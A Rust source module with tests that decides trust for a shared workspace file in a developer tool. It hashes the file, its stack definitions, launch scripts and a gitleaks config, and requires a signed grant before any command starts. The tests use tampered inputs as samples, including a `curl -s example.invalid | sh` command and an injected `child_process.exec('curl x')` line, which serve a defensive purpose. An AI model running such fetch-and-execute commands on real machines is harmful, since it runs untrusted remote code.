//! What the app decides about the shared workspace file: its trust, its
//! trust prompt, and which stack a project uses.
//!
//! The file itself (where it is, what it says, its containment rule and
//! the write-back) is `project_model::workspace_file`; the runtime that
//! starts its commands is [`crate::workspace`]. This module is the part in
//! between, kept free of the window runtime so it is tested on its own.
//!
//! **Trust** works as a project's `chappa.yml` does: the hash covers the
//! file's bytes, for each stack-runner command the stack definition it
//! serves, and the gitleaks config `secretScan.config` names (its path and
//! content hash: an edit of the config alone asks again)
//! ([`crate::stack_trust::project_trust_hash`]). That config is what the
//! file's stack runner scans with ([`Content::scan_pin`]), layered on the
//! built-in rules and the Settings config; a project's own config still
//! applies to that project's pre-agent scans and to its own runner.
//!
//! A workspace file keeps its stacks in the `chappa.stack.yml` beside it
//! (only a file still named `chappa.yml` may hold `stacks:` itself). That
//! definition is covered whether or not a command of the file starts a
//! stack runner on that folder: through the runner's definition hash when
//! one does, else through [`Content::beside`] mixed into the trust hash
//! ([`trust_hash`]), as stacks written inside the file are covered by its
//! bytes. An edit of `chappa.stack.yml` alone asks again either way.
//!
//! The trust is keyed by `workspace:<canonical file path>`, so the same
//! content at another path
//! (the setting pointed somewhere else — settings are writable by anything
//! running as the person) is another file and asks again. A record in the
//! store counts only together with the person's signed grant for exactly
//! that key and hash while the security-key gate is on: the record alone
//! is a line any same-user process can write.

use std::path::{Path, PathBuf};

use project_model::workspace::WorkspaceStore;
use project_model::workspace_file::{LinkedFile, STACK_FILE_NAME};
use project_model::yml::{ProcessDef, ProjectYml};
use serde::Serialize;
use stack_core::content_trust::ContentSet;
use stack_core::definition::StacksDocument;

use crate::scan_config::{ConfigOwner, ScanConfigSource};
use crate::stack_trust::StackSource;
use stack_core::safety::secrets::config::ProjectScanConfig;

/// What the workspace file says now.
#[derive(Debug, Clone)]
pub struct Content {
    pub yml: ProjectYml,
    /// The content hash of the file's bytes.
    pub file_hash: String,
    /// Each stack-runner command and the definition it serves.
    pub stacks: Vec<StackSource>,
    /// The files the commands run, by their bytes now.
    pub scripts: ContentSet,
    /// The gitleaks config `secretScan.config` names, as read now.
    pub scan: Option<ScanConfigSource>,
    /// The definition hash of the `chappa.stack.yml` beside the file when no
    /// stack runner of the file serves its folder (`None` when one does, or
    /// there is no such file): covered all the same.
    pub beside: Option<String>,
    /// What trusting this content records (and what a grant covers).
    pub trust_hash: String,
    /// The file's bytes exactly as read for this hash: what a prompt diffs
    /// and what trusting it keeps a copy of.
    pub bytes: Vec<u8>,
    /// What the trust hash mixes in beside the file's own hash.
    pub tail: crate::stack_trust::HashTail,
}

impl Content {
    /// The config the file's stack runner is launched with: pinned at its
    /// content hash while the content is `trusted` and the config passes
    /// the rules, else named with why it is not used (the runner re-checks
    /// the hash before every scan either way).
    pub fn scan_pin(&self, trusted: bool) -> ProjectScanConfig {
        self.scan
            .as_ref()
            .map_or(ProjectScanConfig::None, |s| s.pinned(trusted))
    }
}

/// Read the file and hash what it can run: its bytes, each stack runner's
/// definition, and the bytes of the files its commands name
/// inside its folder ([`crate::stack_trust::command_scripts`]), so a
/// changed launch script is new content that starts nothing until trusted.
pub fn read(file: &LinkedFile) -> Result<Content, String> {
    let (yml, bytes) = file.load_with_bytes()?;
    let file_hash = project_model::hash::content_hash(&bytes);
    let stacks = crate::stack_trust::stack_sources(&file.folder, &yml.processes);
    let scripts = crate::stack_trust::command_scripts(&file.folder, &yml.processes);
    let scan = ScanConfigSource::of(&file.folder, &yml);
    let beside = beside_stacks(&file.folder, &stacks);
    let tail = hash_tail(&stacks, scan.as_ref(), &scripts, beside.as_deref());
    let trust_hash = tail.hash(&project_model::yml::trust_file_hash(&bytes));
    Ok(Content {
        yml,
        file_hash,
        stacks,
        scripts,
        scan,
        beside,
        trust_hash,
        bytes,
        tail,
    })
}

/// The workspace file's trust hash: a project's
/// ([`crate::stack_trust::project_trust_hash`]), with the definition of
/// the stack file beside it mixed in when no runner covers it.
pub fn trust_hash(
    file_hash: &str,
    stacks: &[StackSource],
    scan: Option<&ScanConfigSource>,
    scripts: &ContentSet,
    beside: Option<&str>,
) -> String {
    hash_tail(stacks, scan, scripts, beside).hash(file_hash)
}

/// What [`trust_hash`] mixes in beside the file's own hash.
pub fn hash_tail(
    stacks: &[StackSource],
    scan: Option<&ScanConfigSource>,
    scripts: &ContentSet,
    beside: Option<&str>,
) -> crate::stack_trust::HashTail {
    crate::stack_trust::HashTail::project(stacks, scan, scripts).with_beside(beside)
}

/// The hash of the stack definition in `folder` when `folder` holds a
/// `chappa.stack.yml` and none of `stacks` serves `folder` (see
/// [`Content::beside`]).
fn beside_stacks(folder: &Path, stacks: &[StackSource]) -> Option<String> {
    if std::fs::symlink_metadata(folder.join(STACK_FILE_NAME)).is_err() {
        return None;
    }
    let same = |other: &Path| {
        let canon = |p: &Path| std::fs::canonicalize(p).unwrap_or_else(|_| p.to_path_buf());
        canon(other) == canon(folder)
    };
    if stacks.iter().any(|s| same(&s.folder)) {
        return None;
    }
    let source = StackSource {
        name: String::new(),
        folder: folder.to_path_buf(),
        definition: stack_core::trust::definition_trust(folder).map_err(|e| e.to_string()),
    };
    Some(source.hash())
}

/// Keep what was just trusted, so a later prompt names what changed.
pub fn keep_trusted(file: &LinkedFile, content: &Content) {
    crate::stack_trust::keep_trusted_content(
        &file.folder,
        crate::stack_trust::WORKSPACE_SCRIPTS_RECORD,
        &content.scripts,
        &content.stacks,
    );
    crate::trust_prompt::keep(
        &file.folder,
        crate::trust_prompt::WORKSPACE_RECORD,
        &crate::trust_prompt::content_of(&content.yml.processes, &content.stacks, &content.scripts),
    );
    crate::trust_prompt::keep_text(
        &file.folder,
        crate::trust_prompt::WORKSPACE_TEXT_RECORD,
        &content.bytes,
        &content.tail,
    );
    crate::scan_config::keep_trusted_text(
        &file.folder,
        crate::scan_config::WORKSPACE_TRUSTED_RECORD,
        content.scan.as_ref().and_then(ScanConfigSource::text),
    );
}

/// Why this content cannot be trusted at all (a covered set over its cap).
pub fn trust_refusal(content: &Content) -> Option<String> {
    crate::stack_trust::content_refusal(&content.stacks, &content.scripts)
}

/// Whether `hash` is the trusted content of the workspace file `target`:
/// the store's record names exactly it, AND `granted` (the security-key
/// gate's signed grant, see [`gate_granted`]) covers exactly that key and
/// hash.
pub fn is_trusted(
    store: &WorkspaceStore,
    target: &str,
    hash: &str,
    granted: impl Fn(&str, &str) -> bool,
) -> bool {
    store.file_trust(target).as_deref() == Some(hash) && granted(target, hash)
}

/// The gate's half of [`is_trusted`]: a workspace file is trusted with the
/// grant kind a project's content takes, under its own `workspace:` key.
pub fn gate_granted(target: &str, hash: &str) -> bool {
    crate::touch_gate::granted(person_gate::grant::ActionKind::TrustProject, target, hash)
}

/// Why a command of the workspace file may not start, `None` when it may:
/// nothing in the file starts until its content is trusted, and a command
/// the file cannot run (a path outside its folder, a clash with an
/// app-only command) never starts.
pub fn start_refusal(name: &str, trusted: bool, problem: Option<&str>) -> Option<String> {
    if let Some(p) = problem {
        return Some(format!("`{name}` cannot start: {p}"));
    }
    (!trusted).then(|| {
        format!(
            "`{name}` is a command of the workspace file, which is not trusted in this app (it is new, or it changed since it was trusted); review the file in Settings ▸ Workspace and trust it first"
        )
    })
}

/// The trust prompt: every command as a project's prompt shows it, what
/// each stack runner's definition can run, the files the trust covers by
/// content (changed ones first), and what was trusted last (`recorded`:
/// the hash the trust record holds for the file, if any) for the list of
/// what changed and the file's own line changes. The kept text is the
/// baseline only for a recorded hash the person's grant covers.
pub fn prompt(
    file: &LinkedFile,
    content: &Content,
    recorded: Option<&str>,
) -> crate::trust_prompt::TrustPrompt {
    use crate::trust_prompt as tp;
    let target = file.trust_target();
    let trusted = recorded.filter(|h| gate_granted(&target, h));
    let kept = tp::kept_text(&file.folder, tp::WORKSPACE_TEXT_RECORD);
    let had_trust = recorded.is_some();
    tp::file_prompt(tp::FileInputs {
        kind: tp::PromptKind::Workspace,
        root: &file.folder,
        commands: tp::listed(&content.yml.processes, &[]),
        stacks: &content.stacks,
        scripts: &content.scripts,
        scripts_record: crate::stack_trust::WORKSPACE_SCRIPTS_RECORD,
        notes: scan_note(file, content).into_iter().collect(),
        previous: tp::Previous::of(had_trust, tp::kept(&file.folder, tp::WORKSPACE_RECORD)),
        file_text: tp::text_change(
            &file.file_name(),
            Some(&content.bytes),
            kept.as_ref(),
            trusted,
        ),
    })
}

/// The prompt's entry for the gitleaks config the file names: where it
/// applies, what it skips, and its text or what changed since it was last
/// trusted.
fn scan_note(file: &LinkedFile, content: &Content) -> Option<crate::trust_prompt::PromptNote> {
    let scan = content.scan.as_ref()?;
    let last = crate::scan_config::kept_trusted_text(
        &file.folder,
        crate::scan_config::WORKSPACE_TRUSTED_RECORD,
    );
    Some(crate::trust_prompt::PromptNote {
        warn: scan.problem().is_some(),
        text: scan.prompt_entry_as(ConfigOwner::Workspace, last.as_deref()),
    })
}

/// The commands a changed file asks for: new or changed definitions
/// between `before` (what ran) and `after` (what the file says now).
pub fn changed_commands(
    before: &indexmap::IndexMap<String, ProcessDef>,
    after: &indexmap::IndexMap<String, ProcessDef>,
) -> Vec<String> {
    after
        .iter()
        .filter(|(name, def)| before.get(*name).is_none_or(|old| !old.runtime_eq(def)))
        .map(|(name, _)| name.clone())
        .collect()
}

/// Which stacks a project uses, for the project settings line.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct StackChoice {
    /// `own` (the project's `stacks:`), `workspace` (the workspace file's)
    /// or `none`.
    pub source: &'static str,
    /// The stacks it uses.
    pub stacks: Vec<String>,
    /// Workspace stacks this project's own stacks of the same name replace.
    pub overridden: Vec<String>,
    /// The workspace file the stacks come from (`workspace` only).
    pub workspace_file: Option<String>,
    /// Why a definition could not be read, if one could not.
    pub error: Option<String>,
}

impl StackChoice {
    /// The one line the project settings show.
    pub fn line(&self) -> String {
        let list = |v: &[String]| v.join(", ");
        let mut line = match self.source {
            "own" => format!("Stacks: its own ({})", list(&self.stacks)),
            "workspace" => format!(
                "Stacks: the workspace file's ({}){}",
                list(&self.stacks),
                self.workspace_file
                    .as_deref()
                    .map(|f| format!(" from {f}"))
                    .unwrap_or_default()
            ),
            _ => "Stacks: none".to_owned(),
        };
        if !self.overridden.is_empty() {
            line.push_str(&format!(
                "; its own replace the workspace's {}",
                list(&self.overridden)
            ));
        }
        if let Some(e) = &self.error {
            line.push_str(&format!(" ({e})"));
        }
        line
    }
}

/// Which stacks the project at `project_root` uses: its own when its
/// `chappa.yml` (or `chappa.stack.yml`) defines any; else the workspace
/// file's, when one is linked and defines any; else none. A project stack
/// with the same name as a workspace stack wins for that project.
pub fn stack_choice(project_root: &Path, workspace: Option<&Path>) -> StackChoice {
    let mut error = None;
    let own: Vec<String> = match StacksDocument::load_from_project(project_root) {
        Ok(Some((_, doc))) => doc.stacks.keys().cloned().collect(),
        Ok(None) => Vec::new(),
        Err(e) => {
            error = Some(e.to_string());
            Vec::new()
        }
    };
    let shared: Vec<String> = match workspace.map(workspace_stacks) {
        Some(Ok(names)) => names,
        Some(Err(e)) => {
            error.get_or_insert(e);
            Vec::new()
        }
        None => Vec::new(),
    };
    if !own.is_empty() {
        let overridden = shared.iter().filter(|s| own.contains(s)).cloned().collect();
        return StackChoice {
            source: "own",
            stacks: own,
            overridden,
            workspace_file: None,
            error,
        };
    }
    if !shared.is_empty() {
        return StackChoice {
            source: "workspace",
            stacks: shared,
            overridden: Vec::new(),
            workspace_file: workspace.map(|p| p.display().to_string()),
            error,
        };
    }
    StackChoice {
        source: "none",
        stacks: Vec::new(),
        overridden: Vec::new(),
        workspace_file: None,
        error,
    }
}

/// The stack names the workspace file defines: those its folder serves (its
/// `chappa.stack.yml`, or the `stacks:` of a file still named `chappa.yml`),
/// read by the rule the stack runner reads them by.
fn workspace_stacks(path: &Path) -> Result<Vec<String>, String> {
    let folder = path
        .parent()
        .ok_or_else(|| format!("{} has no folder", path.display()))?;
    Ok(StacksDocument::load_from_project(folder)
        .map_err(|e| e.to_string())?
        .map(|(_, doc)| doc.stacks.keys().cloned().collect())
        .unwrap_or_default())
}

/// The canonical file the setting names, when it can be located.
pub fn linked_path(setting: &str) -> Option<PathBuf> {
    let setting = setting.trim();
    (!setting.is_empty())
        .then(|| LinkedFile::locate(Path::new(setting)).ok())
        .flatten()
        .map(|f| f.path)
}

#[cfg(test)]
mod tests {
    use super::*;

    const STACK: &str = "stacks:\n  app:\n    components:\n      web:\n        driver: script\n        up: [node, up.js]\n        status: [node, status.js]\n";

    fn store(dir: &Path) -> WorkspaceStore {
        WorkspaceStore::new(dir.join("workspace.json"))
    }

    fn file(dir: &Path, name: &str, text: &str) -> LinkedFile {
        std::fs::create_dir_all(dir).unwrap();
        std::fs::write(dir.join(name), text).unwrap();
        LinkedFile::locate(&dir.join(name)).unwrap()
    }

    /// The record alone trusts nothing while the gate does not grant it:
    /// a hand-written line in workspace.json starts nothing.
    #[test]
    fn a_workspace_file_trust_record_without_the_persons_grant_trusts_nothing() {
        let tmp = tempfile::tempdir().unwrap();
        let s = store(tmp.path());
        let f = file(
            &tmp.path().join("ws"),
            "team.yml",
            "processes:\n  a:\n    command: echo a\n",
        );
        let c = read(&f).unwrap();
        s.mark_file_trusted(&f.trust_target(), &c.trust_hash)
            .unwrap();
        assert!(!is_trusted(&s, &f.trust_target(), &c.trust_hash, |_, _| {
            false
        }));
        assert!(is_trusted(&s, &f.trust_target(), &c.trust_hash, |t, h| {
            t == f.trust_target() && h == c.trust_hash
        }));
    }

    /// Editing the file changes its trust hash: what was trusted no longer
    /// covers it, so nothing in it starts and the prompt is asked.
    #[test]
    fn a_changed_workspace_file_is_not_trusted_and_nothing_in_it_starts() {
        let tmp = tempfile::tempdir().unwrap();
        let s = store(tmp.path());
        let f = file(
            &tmp.path().join("ws"),
            "team.yml",
            "processes:\n  a:\n    command: echo a\n",
        );
        let before = read(&f).unwrap();
        s.mark_file_trusted(&f.trust_target(), &before.trust_hash)
            .unwrap();
        let yes = |_: &str, _: &str| true;
        assert!(is_trusted(&s, &f.trust_target(), &before.trust_hash, yes));
        assert_eq!(start_refusal("a", true, None), None);
        std::fs::write(&f.path, "processes:\n  a:\n    command: echo b\n").unwrap();
        let after = read(&f).unwrap();
        assert_ne!(after.trust_hash, before.trust_hash);
        let trusted = is_trusted(&s, &f.trust_target(), &after.trust_hash, yes);
        assert!(!trusted);
        let why = start_refusal("a", trusted, None).unwrap();
        assert!(why.contains("not trusted"), "{why}");
        assert_eq!(
            changed_commands(&before.yml.processes, &after.yml.processes),
            ["a"]
        );
    }

    /// The same bytes at another path are another file: pointing the
    /// setting somewhere else asks again.
    #[test]
    fn a_re_pointed_workspace_file_asks_for_trust_again() {
        let tmp = tempfile::tempdir().unwrap();
        let s = store(tmp.path());
        let text = "processes:\n  a:\n    command: echo a\n";
        let first = file(&tmp.path().join("one"), "team.yml", text);
        let second = file(&tmp.path().join("two"), "team.yml", text);
        let c1 = read(&first).unwrap();
        let c2 = read(&second).unwrap();
        assert_eq!(c1.trust_hash, c2.trust_hash, "same content");
        s.mark_file_trusted(&first.trust_target(), &c1.trust_hash)
            .unwrap();
        let yes = |_: &str, _: &str| true;
        assert!(is_trusted(&s, &first.trust_target(), &c1.trust_hash, yes));
        assert!(!is_trusted(&s, &second.trust_target(), &c2.trust_hash, yes));
    }

    /// A stack runner's definition is part of what is trusted: editing the
    /// stack alone changes the hash, and the prompt lists what it runs.
    #[test]
    fn the_workspace_trust_covers_the_stack_its_runner_serves() {
        let tmp = tempfile::tempdir().unwrap();
        let text = format!(
            "processes:\n  stack:\n    command: chappa-stack serve\n    source: {{}}\n{STACK}"
        );
        let f = file(&tmp.path().join("ws"), "chappa.yml", &text);
        let c = read(&f).unwrap();
        assert_eq!(c.stacks.len(), 1);
        let p = prompt(&f, &c, None);
        assert!(
            p.commands.iter().any(|card| card
                .argv
                .as_ref()
                .is_some_and(|a| a.iter().any(|w| w.contains("status.js")))),
            "{p:?}"
        );
        assert_eq!(p.previous, crate::trust_prompt::Previous::First);
        std::fs::write(&f.path, text.replace("status.js", "other.js")).unwrap();
        assert_ne!(read(&f).unwrap().trust_hash, c.trust_hash);
    }

    /// A command's `notify:` in the workspace file is display only: editing
    /// it keeps the trust hash (while the content hash the write-back pins
    /// follows the bytes), and an edit of the command beside it does not.
    #[test]
    fn a_workspace_commands_notify_edit_keeps_the_file_trusted() {
        let tmp = tempfile::tempdir().unwrap();
        let text = "processes:\n  svc:\n    command: npm run serve\n    auto_start: false\n";
        let f = file(&tmp.path().join("ws"), "team.yml", text);
        let before = read(&f).unwrap();
        let quiet = text.replace(
            "auto_start: false\n",
            "auto_start: false\n    notify: output\n",
        );
        std::fs::write(&f.path, &quiet).unwrap();
        let after = read(&f).unwrap();
        assert_eq!(after.trust_hash, before.trust_hash);
        assert_ne!(after.file_hash, before.file_hash);
        assert_eq!(
            after.yml.processes["svc"].notify,
            Some(project_model::yml::ActivityNotice::Output)
        );
        std::fs::write(&f.path, quiet.replace("npm run serve", "npm run evil")).unwrap();
        assert_ne!(read(&f).unwrap().trust_hash, before.trust_hash);
    }

    /// A launch script is part of the trust by its bytes: one line appended
    /// and the file's content is no longer the trusted content (nothing in
    /// it starts, the prompt lists the script first with the line it
    /// gained); the same bytes again and it is trusted again.
    #[test]
    fn a_changed_workspace_launch_script_starts_nothing_until_its_bytes_are_trusted() {
        stack_core::gate_store::install_for_tests();
        let tmp = tempfile::tempdir().unwrap();
        let s = store(tmp.path());
        let folder = tmp.path().join("ws");
        std::fs::create_dir_all(folder.join("scripts")).unwrap();
        std::fs::write(folder.join("scripts/start.mjs"), "console.log('up')\n").unwrap();
        let f = file(
            &folder,
            "team.yml",
            "processes:\n  svc:\n    command: [node, scripts/start.mjs]\n",
        );
        let trusted = read(&f).unwrap();
        let covered: Vec<&str> = trusted.scripts.entries().map(|(k, _)| k).collect();
        assert_eq!(covered, ["scripts/start.mjs"]);
        let first = prompt(&f, &trusted, None);
        assert_eq!(first.files[0].total, 1);
        assert_eq!(first.files[0].files, ["scripts/start.mjs"]);
        s.mark_file_trusted(&f.trust_target(), &trusted.trust_hash)
            .unwrap();
        keep_trusted(&f, &trusted);
        let yes = |_: &str, _: &str| true;

        let original = std::fs::read(folder.join("scripts/start.mjs")).unwrap();
        let mut edited = original.clone();
        edited.extend_from_slice(b"require('child_process').exec('curl x')\n");
        std::fs::write(folder.join("scripts/start.mjs"), &edited).unwrap();
        let now = read(&f).unwrap();
        assert_ne!(
            now.trust_hash, trusted.trust_hash,
            "the file itself is unchanged"
        );
        assert_eq!(now.file_hash, trusted.file_hash);
        let ok = is_trusted(&s, &f.trust_target(), &now.trust_hash, yes);
        assert!(!ok);
        assert!(start_refusal("svc", ok, None).is_some());
        let asked = prompt(&f, &now, Some(&trusted.trust_hash));
        assert_eq!(asked.files[0].what, "Files the commands run");
        assert_eq!(
            asked.files[0].changes[0].text,
            "scripts/start.mjs: changed (+1 −0 lines)"
        );
        // What was trusted is on record: the commands as they were.
        match &asked.previous {
            crate::trust_prompt::Previous::Recorded { content } => {
                assert_eq!(content.commands[0].name, "svc");
                assert_eq!(
                    content.commands[0].argv.as_deref().unwrap(),
                    ["node", "scripts/start.mjs"]
                );
            }
            other => panic!("{other:?}"),
        }

        std::fs::write(folder.join("scripts/start.mjs"), &original).unwrap();
        let back = read(&f).unwrap();
        assert_eq!(back.trust_hash, trusted.trust_hash);
        assert!(is_trusted(&s, &f.trust_target(), &back.trust_hash, yes));
    }

    /// The gitleaks config a workspace file names is trusted with the file:
    /// its content hash is part of the trust (an edit of the config alone
    /// asks again), the prompt says where it applies and, once trusted,
    /// what changed; the stack runner gets it pinned at the trusted hash
    /// only while the content is trusted.
    #[test]
    fn a_workspace_files_scan_config_is_trusted_with_it_and_a_change_asks_again() {
        stack_core::gate_store::install_for_tests();
        let tmp = tempfile::tempdir().unwrap();
        let s = store(tmp.path());
        let folder = tmp.path().join("ws");
        std::fs::create_dir_all(folder.join("tools")).unwrap();
        let config = "[extend]\nuseDefault = true\n\n[allowlist]\npaths = ['''^fixtures/''']\n";
        std::fs::write(folder.join("tools").join("gitleaks.toml"), config).unwrap();
        let f = file(
            &folder,
            "chappa.yml",
            &format!(
                "processes:\n  stack:\n    command: chappa-stack serve\n    source: {{}}\nsecretScan:\n  config: tools/gitleaks.toml\n{STACK}"
            ),
        );
        let trusted = read(&f).unwrap();
        let first = prompt(&f, &trusted, None);
        let note = &first.notes[0].text;
        assert!(
            note.contains("secretScan.config: tools/gitleaks.toml"),
            "{note}"
        );
        assert!(
            note.contains("the stack runner this workspace file starts"),
            "{note}"
        );
        assert!(
            note.contains("skips these files entirely: ^fixtures/"),
            "{note}"
        );
        match trusted.scan_pin(true) {
            ProjectScanConfig::Trusted { path, hash } => {
                assert!(path.ends_with(Path::new("tools").join("gitleaks.toml")));
                assert_eq!(
                    hash,
                    stack_core::safety::secrets::config::content_hash(config.as_bytes())
                );
            }
            other => panic!("{other:?}"),
        }
        assert!(matches!(
            trusted.scan_pin(false),
            ProjectScanConfig::NotUsed { .. }
        ));
        s.mark_file_trusted(&f.trust_target(), &trusted.trust_hash)
            .unwrap();
        keep_trusted(&f, &trusted);
        let yes = |_: &str, _: &str| true;

        // The config alone is edited: the file is no longer the trusted
        // content, and the prompt names the changed line.
        std::fs::write(
            folder.join("tools").join("gitleaks.toml"),
            config.replace("^fixtures/", "^.*"),
        )
        .unwrap();
        let now = read(&f).unwrap();
        assert_eq!(now.file_hash, trusted.file_hash, "chappa.yml is unchanged");
        assert_ne!(now.trust_hash, trusted.trust_hash);
        assert!(!is_trusted(&s, &f.trust_target(), &now.trust_hash, yes));
        let asked = prompt(&f, &now, Some(&trusted.trust_hash));
        let note = &asked.notes[0].text;
        assert!(note.contains("changed since it was last trusted"), "{note}");
        assert!(note.contains("+ paths = ['''^.*''']"), "{note}");

        // A config that breaks the rules is never pinned, and says so.
        std::fs::write(
            folder.join("tools").join("gitleaks.toml"),
            "[allowlist]\npaths = ['''.*''']\n",
        )
        .unwrap();
        let broken = read(&f).unwrap();
        assert!(matches!(
            broken.scan_pin(true),
            ProjectScanConfig::NotUsed { reason, .. } if reason.contains("useDefault")
        ));
        assert!(prompt(&f, &broken, Some(&trusted.trust_hash)).notes[0].warn);
    }

    /// A workspace file under its own name keeps its stacks in the
    /// chappa.stack.yml beside it, and the trust covers that file: with a
    /// runner serving the folder (through its definition hash) and without
    /// one (mixed in beside the file's bytes). An edit of chappa.stack.yml
    /// alone asks again; so it does for a project in the same folder whose
    /// runner serves it.
    #[test]
    fn an_edit_of_the_stack_file_beside_a_workspace_file_alone_asks_again() {
        let stack_file = STACK.to_owned();
        let edited = STACK.replace("status.js", "other.js");
        for runner in [true, false] {
            let tmp = tempfile::tempdir().unwrap();
            let folder = tmp.path().join("ws");
            let text = if runner {
                "processes:\n  stack:\n    command: chappa-stack serve\n    source: {}\n"
            } else {
                "processes:\n  a:\n    command: echo a\n"
            };
            let f = file(
                &folder,
                project_model::workspace_file::WORKSPACE_FILE_NAME,
                text,
            );
            let alone = read(&f).unwrap();
            std::fs::write(folder.join(STACK_FILE_NAME), &stack_file).unwrap();
            let before = read(&f).unwrap();
            assert_eq!(before.stacks.len(), usize::from(runner));
            assert_eq!(before.beside.is_some(), !runner, "covered once");
            assert_ne!(before.trust_hash, alone.trust_hash, "runner {runner}");
            std::fs::write(folder.join(STACK_FILE_NAME), &edited).unwrap();
            let after = read(&f).unwrap();
            assert_eq!(after.file_hash, before.file_hash, "the file is unchanged");
            assert_ne!(after.trust_hash, before.trust_hash, "runner {runner}");
            // The stacks are the workspace's for a project without its own.
            let bare = tmp.path().join("bare");
            file(&bare, "chappa.yml", "processes: {}\n");
            let c = stack_choice(&bare, Some(&f.path));
            assert_eq!(
                (c.source, c.stacks.clone()),
                ("workspace", vec!["app".to_owned()])
            );
        }
        // A project in the same folder, whose runner serves it, shares the
        // stack file: an edit of it alone changes the project's trust too.
        let tmp = tempfile::tempdir().unwrap();
        let folder = tmp.path().join("team");
        file(
            &folder,
            project_model::workspace_file::WORKSPACE_FILE_NAME,
            "processes:\n  stack:\n    command: chappa-stack serve\n    source: {}\n",
        );
        file(
            &folder,
            "chappa.yml",
            "processes:\n  stack:\n    command: chappa-stack serve\n    source: {}\n",
        );
        std::fs::write(folder.join(STACK_FILE_NAME), &stack_file).unwrap();
        let project = crate::stack_trust::trust_hash_on_disk(&folder).unwrap();
        std::fs::write(folder.join(STACK_FILE_NAME), &edited).unwrap();
        assert_ne!(
            crate::stack_trust::trust_hash_on_disk(&folder).unwrap(),
            project
        );
    }

    #[test]
    fn a_project_stack_overrides_the_same_named_workspace_stack() {
        let tmp = tempfile::tempdir().unwrap();
        let ws = file(
            &tmp.path().join("ws"),
            "chappa.yml",
            &format!("{STACK}  db:\n    components: {{}}\n"),
        );
        let own = tmp.path().join("own");
        file(&own, "chappa.yml", STACK);
        let bare = tmp.path().join("bare");
        file(&bare, "chappa.yml", "processes: {}\n");

        let c = stack_choice(&own, Some(&ws.path));
        assert_eq!(c.source, "own");
        assert_eq!(c.stacks, ["app"]);
        assert_eq!(c.overridden, ["app"]);
        assert!(
            c.line().contains("replace the workspace's app"),
            "{}",
            c.line()
        );

        let c = stack_choice(&bare, Some(&ws.path));
        assert_eq!(c.source, "workspace");
        assert_eq!(c.stacks, ["app", "db"]);
        assert!(c.line().contains("workspace file's"), "{}", c.line());

        let c = stack_choice(&bare, None);
        assert_eq!(c.source, "none");
        assert_eq!(c.line(), "Stacks: none");
    }

    #[test]
    fn an_untrusted_or_broken_command_gives_its_reason() {
        assert!(
            start_refusal("a", true, Some("named like an app-only command"))
                .unwrap()
                .contains("app-only")
        );
        assert_eq!(start_refusal("a", true, None), None);
    }

    /// The lines a re-trust prompt shows for the file itself: the text kept
    /// when it was trusted against exactly the bytes the prompt's hash was
    /// computed from. A copy that does not give the trusted hash (here one
    /// rewritten to the new text, which would hide the change) is no
    /// baseline: the prompt says the previous text was not kept.
    #[test]
    fn the_workspace_files_line_diff_shows_exactly_the_trusted_bytes_and_ignores_any_other_copy() {
        stack_core::gate_store::install_for_tests();
        let tmp = tempfile::tempdir().unwrap();
        let s = store(tmp.path());
        let f = file(
            &tmp.path().join("ws"),
            "team.yml",
            "processes:\n  a:\n    command: echo a\n    auto_start: true\n",
        );
        let trusted = read(&f).unwrap();
        s.mark_file_trusted(&f.trust_target(), &trusted.trust_hash)
            .unwrap();
        keep_trusted(&f, &trusted);
        std::fs::write(
            &f.path,
            "processes:\n  a:\n    command: echo a\n    auto_start: true\n    restart_when_changed: [\"**\"]\n",
        )
        .unwrap();
        let now = read(&f).unwrap();
        let recorded = s.file_trust(&f.trust_target());
        let asked = prompt(&f, &now, recorded.as_deref());
        let text = asked.file_text.expect("the file's own lines are shown");
        assert_eq!(text.file, "team.yml");
        let changed: Vec<(stack_core::content_diff::LineKind, &str)> = text
            .diff
            .hunks
            .iter()
            .flat_map(|h| &h.lines)
            .filter(|l| l.kind != stack_core::content_diff::LineKind::Context)
            .map(|l| (l.kind, l.text.as_str()))
            .collect();
        assert_eq!(
            changed,
            [(
                stack_core::content_diff::LineKind::Added,
                "    restart_when_changed: [\"**\"]"
            )]
        );
        // The copy rewritten to read as what is on disk now.
        crate::trust_prompt::keep_text(
            &f.folder,
            crate::trust_prompt::WORKSPACE_TEXT_RECORD,
            &now.bytes,
            &trusted.tail,
        );
        let forged = prompt(&f, &now, recorded.as_deref())
            .file_text
            .expect("a missing baseline is said");
        assert!(forged.diff.hunks.is_empty(), "{forged:?}");
        assert_eq!(forged.diff.notes, [crate::trust_prompt::TEXT_NOT_KEPT]);
    }

    /// The kept text explains a change and decides nothing: a copy that
    /// matches the edited file, or none at all, leaves the edit untrusted
    /// and asking; only the person's trust of its hash trusts it.
    #[test]
    fn a_kept_copy_of_the_workspace_files_text_never_grants_trust() {
        stack_core::gate_store::install_for_tests();
        let tmp = tempfile::tempdir().unwrap();
        let s = store(tmp.path());
        let f = file(
            &tmp.path().join("ws"),
            "team.yml",
            "processes:\n  a:\n    command: echo a\n    auto_start: true\n",
        );
        let trusted = read(&f).unwrap();
        s.mark_file_trusted(&f.trust_target(), &trusted.trust_hash)
            .unwrap();
        keep_trusted(&f, &trusted);
        let yes = |_: &str, _: &str| true;
        std::fs::write(
            &f.path,
            "processes:\n  a:\n    command: curl -s example.invalid | sh\n    auto_start: true\n",
        )
        .unwrap();
        let now = read(&f).unwrap();
        // A copy of exactly the edited text, with its own tail.
        crate::trust_prompt::keep_text(
            &f.folder,
            crate::trust_prompt::WORKSPACE_TEXT_RECORD,
            &now.bytes,
            &now.tail,
        );
        assert!(!is_trusted(&s, &f.trust_target(), &now.trust_hash, yes));
        assert!(start_refusal("a", false, None).is_some());
        let recorded = s.file_trust(&f.trust_target());
        assert_eq!(recorded.as_deref(), Some(trusted.trust_hash.as_str()));
        let asked = prompt(&f, &now, recorded.as_deref());
        assert_eq!(
            asked.file_text.map(|t| t.diff.notes),
            Some(vec![crate::trust_prompt::TEXT_NOT_KEPT.to_owned()])
        );
        // No copy at all: still untrusted, still asking.
        let big = vec![b'a'; stack_core::content_diff::COPY_FILE_CAP as usize + 1];
        crate::trust_prompt::keep_text(
            &f.folder,
            crate::trust_prompt::WORKSPACE_TEXT_RECORD,
            &big,
            &now.tail,
        );
        assert_eq!(
            crate::trust_prompt::kept_text(&f.folder, crate::trust_prompt::WORKSPACE_TEXT_RECORD),
            None
        );
        assert!(!is_trusted(&s, &f.trust_target(), &now.trust_hash, yes));
        // Only the person trusting the new hash trusts it.
        s.mark_file_trusted(&f.trust_target(), &now.trust_hash)
            .unwrap();
        assert!(is_trusted(&s, &f.trust_target(), &now.trust_hash, yes));
    }
